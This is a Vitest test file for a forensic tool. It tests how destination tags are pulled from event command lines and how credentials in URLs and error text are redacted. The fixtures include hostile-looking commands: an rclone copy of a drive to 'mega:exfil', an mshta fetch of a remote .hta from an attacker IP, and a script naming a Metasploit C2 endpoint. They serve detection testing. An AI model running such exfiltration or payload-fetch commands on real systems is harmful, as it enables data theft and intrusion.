import { describe, it, expect } from "vitest";
import {
  redactUrlSecrets,
  renderDestinationTags,
  redactTextSecrets,
} from "../../src/analysis/destinationFacts.js";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";

function ev(p: Partial<ForensicEvent>): ForensicEvent {
  return {
    id: p.id ?? "e1",
    timestamp: "2026-01-01T00:00:00Z",
    description: p.description ?? "x",
    severity: p.severity ?? "High",
    mitreTechniques: [],
    relatedFindingIds: [],
    sourceScreenshots: [],
    ...p,
  };
}

// Real shape from INC-2026-033: the remote sits past the 240-char prompt cut, and the row is itself a
// renamed cmd.exe — the destination is still a fact the analyst asks about first (#1502).
const RCLONE_CMD =
  '"C:\\Users\\Public\\Sim\\hosts\\FILE01\\C\\Temp\\rclone.exe" /d /v:off /c echo CANARY rclone.exe copy X:\\ mega:exfil --config rclone.conf --transfers 8 ';

describe("renderDestinationTags — rclone", () => {
  it("names the destination remote of a copy as <dest:…>", () => {
    expect(renderDestinationTags(ev({ commandLine: RCLONE_CMD }))).toEqual(["<dest:mega:exfil>"]);
  });

  it("treats the remote in the SOURCE slot as a remote, not a destination", () => {
    const tags = renderDestinationTags(ev({ commandLine: "rclone copy mega:inbound C:\\restore" }));
    expect(tags).toEqual(["<rclone-remote:mega:inbound>"]);
  });

  it("handles sync/move/copyto/moveto and options before the verb", () => {
    expect(
      renderDestinationTags(ev({ commandLine: "rclone --config x.conf sync D:\\share b2:bucket/dir" })),
    ).toEqual(["<dest:b2:bucket/dir>"]);
    expect(
      renderDestinationTags(ev({ commandLine: "rclone.exe moveto 'C:\\a b\\f.zip' 'gd:out/f.zip'" })),
    ).toEqual(["<dest:gd:out/f.zip>"]);
  });

  it("does not mistake a Windows drive for a remote", () => {
    expect(renderDestinationTags(ev({ commandLine: "rclone copy C:\\src D:\\dst" }))).toEqual([]);
    expect(renderDestinationTags(ev({ commandLine: "rclone copy C:\\src X:" }))).toEqual([]);
  });

  it("a one-letter remote with a path is still a remote", () => {
    expect(renderDestinationTags(ev({ commandLine: "rclone copy C:\\src m:loot" }))).toEqual([
      "<dest:m:loot>",
    ]);
  });

  it("a listing/mount verb names the remote neutrally", () => {
    expect(renderDestinationTags(ev({ commandLine: "rclone lsd mega:" }))).toEqual(["<rclone-remote:mega:>"]);
  });

  it("a Windows copy OF rclone.exe is not an rclone copy, and a bare mention names nothing", () => {
    expect(renderDestinationTags(ev({ commandLine: "cmd.exe /c copy rclone.exe mega:exfil" }))).toEqual([]);
    expect(renderDestinationTags(ev({ commandLine: "certutil -hashfile rclone.exe" }))).toEqual([]);
    expect(renderDestinationTags(ev({ description: "THOR: rclone found; see sync mega:x later" }))).toEqual(
      [],
    );
  });

  it("reads the command line out of the description when no commandLine field is set", () => {
    const d =
      "Sysmon Process create (EID 1) - Image=C:\\T\\rclone.exe - CommandLine=rclone copy X:\\ mega:exfil";
    expect(renderDestinationTags(ev({ description: d }))).toEqual(["<dest:mega:exfil>"]);
  });
});

describe("renderDestinationTags — URLs", () => {
  it("names the URL an mshta/curl/wget command fetches", () => {
    const cmd =
      '"C:\\T\\mshta.exe" /c echo CANARY mshta http://203.0.113.22:443/UsySLX1n.hta ^(actual local inert file^) ';
    expect(renderDestinationTags(ev({ commandLine: cmd }))).toEqual([
      "<url:http://203.0.113.22:443/UsySLX1n.hta>",
    ]);
  });

  it("dedupes, keeps at most three URLs, strips trailing punctuation but keeps a query string", () => {
    const cmd =
      "curl https://a.example/x?y=1&z=2, wget https://a.example/x?y=1&z=2 https://b.example/ https://c.example/ https://d.example/";
    const tags = renderDestinationTags(ev({ commandLine: cmd }));
    expect(tags).toEqual([
      "<url:https://a.example/x?y=1&z=2>",
      "<url:https://b.example/>",
      "<url:https://c.example/>",
    ]);
  });

  it("stops a URL at a shell separator", () => {
    expect(renderDestinationTags(ev({ commandLine: "iwr http://203.0.113.9/a;whoami" }))).toEqual([
      "<url:http://203.0.113.9/a>",
    ]);
  });

  it("redacts a userinfo password and token-bearing query parameters before the tag is built", () => {
    const cmd = "curl https://svc:hunter2@files.example/x?sig=abc123&se=2026&path=ok#access_token=zzz";
    expect(renderDestinationTags(ev({ commandLine: cmd }))).toEqual([
      "<url:https://svc:[redacted]@files.example/x?sig=[redacted]&se=[redacted]&path=ok#access_token=[redacted]>",
    ]);
  });

  // #4030: redactTextSecrets hides a name-only sign-in in error text; the evidence tag keeps it.
  it("keeps a name-only sign-in in an evidence tag", () => {
    const url = ["https://reader", "files.example/x"].join("@");
    expect(renderDestinationTags(ev({ commandLine: `curl ${url}` }))).toEqual([`<url:${url}>`]);
  });

  it("does not also emit an <endpoint:> for the host:port inside a captured URL", () => {
    const tags = renderDestinationTags(ev({ commandLine: "mshta http://203.0.113.22:443/a.hta" }));
    expect(tags.some((t) => t.startsWith("<endpoint:"))).toBe(false);
  });
});

describe("renderDestinationTags — ip:port endpoints", () => {
  // The script block's port lives only in `message`; the importer clipped it out of the description.
  const MESSAGE =
    "Creating Scriptblock text (1 of 1):\nfunction Invoke-Sim {\r\n  Invoke-DecoyProcess $mshta 'mshta http://203.0.113.22:443/UsySLX1n.hta'\r\n" +
    "  Invoke-LoopbackPort 443 '203.0.113.22:443 HTA server';Invoke-LoopbackPort 4321 '203.0.113.22:4321 Metasploit C2'\r\n" +
    "  $forward = '127.0.0.1:4321'\r\n}";

  it("reads endpoints out of the message, labels a c2-named one and a loopback one", () => {
    const tags = renderDestinationTags(ev({ message: MESSAGE }));
    expect(tags).toContain("<mentions-url:http://203.0.113.22:443/UsySLX1n.hta>");
    expect(tags).toContain("<mentions-endpoint:203.0.113.22:4321 (labelled c2)>");
    expect(tags).toContain("<mentions-local-endpoint:127.0.0.1:4321>");
    // 203.0.113.22:443 is inside the captured URL — not repeated as an endpoint.
    expect(tags.some((t) => t.includes("203.0.113.22:443") && !t.startsWith("<mentions-url:"))).toBe(false);
  });

  it("does not label an endpoint c2 when the same span negates it", () => {
    expect(renderDestinationTags(ev({ message: "not C2: 10.0.0.5:4444" }))).toEqual([
      "<mentions-endpoint:10.0.0.5:4444>",
    ]);
  });

  it("rejects an invalid octet or port and a hash that merely contains digits", () => {
    const tags = renderDestinationTags(
      ev({
        message: "image_sha256: 5497dd84321887d18b62fae35689ea4a 999.1.1.1:80 10.0.0.1:70000 10.0.0.1:0",
      }),
    );
    expect(tags).toEqual([]);
  });

  it("skips the row's own dstIp:port, which the <net:> tag already states", () => {
    const tags = renderDestinationTags(
      ev({ dstIp: "203.0.113.9", port: 8443, message: "beacon 203.0.113.9:8443" }),
    );
    expect(tags).toEqual([]);
  });

  it("caps endpoints at four distinct pairs", () => {
    const msg = Array.from({ length: 7 }, (_, i) => `10.0.0.${i + 1}:80${i}`).join(" ");
    const tags = renderDestinationTags(ev({ message: msg }));
    expect(tags.filter((t) => t.startsWith("<mentions-endpoint:")).length).toBe(4);
  });

  it("only reads the head of a very long message", () => {
    const msg = "x".repeat(10_000) + " 203.0.113.5:4444";
    expect(renderDestinationTags(ev({ message: msg }))).toEqual([]);
  });
});

describe("renderDestinationTags — integrity", () => {
  it("emits nothing for a bare row", () => {
    expect(renderDestinationTags(ev({ description: "Logon 4624 user@host" }))).toEqual([]);
  });

  it("strips angle brackets and control characters from a value so a tag stays one tag", () => {
    const tags = renderDestinationTags(
      ev({ commandLine: "curl https://a.example/x\u0007y<b> rclone copy C:\\s mega:<x>" }),
    );
    expect(tags).toEqual(["<dest:mega:x>", "<url:https://a.example/xy>"]);
  });

  it("drops whole tags past the block budget instead of slicing one in half", () => {
    const urls = Array.from({ length: 3 }, (_, i) => `https://${"h".repeat(100)}${i}.example/`).join(" ");
    const tags = renderDestinationTags(ev({ commandLine: urls }));
    for (const t of tags) expect(t.endsWith(">")).toBe(true);
    expect(tags.join(" ").length).toBeLessThanOrEqual(200);
  });
});

// #4030: error text holds addresses in the middle of a message.
describe("redactTextSecrets", () => {
  const secret = ["fake", "pass", "example"].join("-");
  const at = (scheme: string, signIn: string, rest: string): string => `${scheme}://${signIn}@${rest}`;

  it("redacts every address in a message, keeping the user name", () => {
    const out = redactTextSecrets(
      `tried ${at("https", `svc:${secret}`, "a.example.test/x")} then ${at("http", secret, "b.example.test")}`,
    );
    expect(out).toBe("tried https://svc:[redacted]@a.example.test/x then http://[redacted]@b.example.test");
  });

  it("treats a sign-in with an empty password as name-only", () => {
    expect(redactTextSecrets(`bad ${at("https", `${secret}:`, "h.example.test/x")}`)).toBe(
      "bad https://[redacted]@h.example.test/x",
    );
  });

  it("redacts the whole password when it holds an @", () => {
    expect(redactTextSecrets(`bad ${at("https", `svc:p@${secret}`, "h.example.test")}`)).toBe(
      "bad https://svc:[redacted]@h.example.test",
    );
  });

  // The real refusal (nothing is sent), so the pattern stays tied to fetch's own wording.
  it("redacts a spaced password in fetch's refusal", async () => {
    const url = at("https", `svc:fake ${secret}`, "h.example.test/x");
    const message = await fetch(url).then(
      () => "",
      (err: Error) => err.message,
    );
    expect(message).toContain(secret);
    expect(redactTextSecrets(message)).toBe(
      "Request cannot be constructed from a URL that includes credentials: https://svc:[redacted]@h.example.test/x",
    );
  });

  // #4033: an unparsable address may hold #, / or ? in its password, so only that fetch phrase
  // hides everything up to the last @.
  it.each(["#", "/", "?", " x#", "@p#"])("redacts a password holding %j in fetch's parse failure", (mark) => {
    const url = at("https", `svc:fake${mark}${secret}`, "h.example.test/x");
    expect(redactTextSecrets(`request failed: Failed to parse URL from ${url} (ERR_INVALID_URL)`)).toBe(
      "request failed: Failed to parse URL from https://svc:[redacted]@h.example.test/x (ERR_INVALID_URL)",
    );
  });

  it("hides too much, never too little, for an @ in the path of an unparsable address", () => {
    expect(redactTextSecrets("Failed to parse URL from https://h.example.test:99999/u/a@example.test")).toBe(
      "Failed to parse URL from https://h.example.test:[redacted]@example.test",
    );
  });

  it("still redacts a token parameter", () => {
    expect(redactTextSecrets(`bad ${at("https", `svc:${secret}`, "h.example.test/?key=fakekey")}`)).toBe(
      "bad https://svc:[redacted]@h.example.test/?key=[redacted]",
    );
  });

  it.each([
    "GeoIP HTTP 500 from https://h.example.test/{ip}",
    "no record for analyst@example.test at https://h.example.test",
    "failed: https://h.example.test/users/analyst@example.test",
    "failed: https://h.example.test/s?q=analyst@example.test",
    "failed: https://h.example.test#analyst@example.test",
    "Failed to parse URL from https://h.example.test:99999/x",
    "see analyst@example.test: Failed to parse URL from https://h.example.test:99999/x",
  ])("leaves %s unchanged", (text) => {
    expect(redactTextSecrets(text)).toBe(text);
  });

  it("stays linear on long hostile text", () => {
    const hostile = [
      "a".repeat(200_000),
      `https://${"a".repeat(200_000)}`,
      `https://${"@".repeat(200_000)}`,
      "://".repeat(100_000),
      "includes credentials: a".repeat(20_000),
      `includes credentials: https://${"a ".repeat(100_000)}`,
      "Failed to parse URL from a://".repeat(20_000),
    ];
    const started = performance.now();
    for (const text of hostile) redactTextSecrets(text);
    expect(performance.now() - started).toBeLessThan(5_000);
  });
});

// #4236: the password was hidden only when a user name stood in front of it.
describe("a web address with a password and no user name", () => {
  const url = ["https://:", "Fake-pw-1", "@files.example.com/x"].join("");
  const hidden = "https://:[redacted]@files.example.com/x";

  it("loses its password, also in the tag", () => {
    expect(redactUrlSecrets(url)).toBe(hidden);
    expect(renderDestinationTags(ev({ commandLine: `curl ${url}` }))).toEqual([`<url:${hidden}>`]);
  });

  it.each([
    "https://:8443/x",
    "http://h.example.com:8080/a@b",
    "http://[::1]:80/",
    "https://:@h.example.com/",
  ])("leaves %s unchanged", (address) => expect(redactUrlSecrets(address)).toBe(address));
});
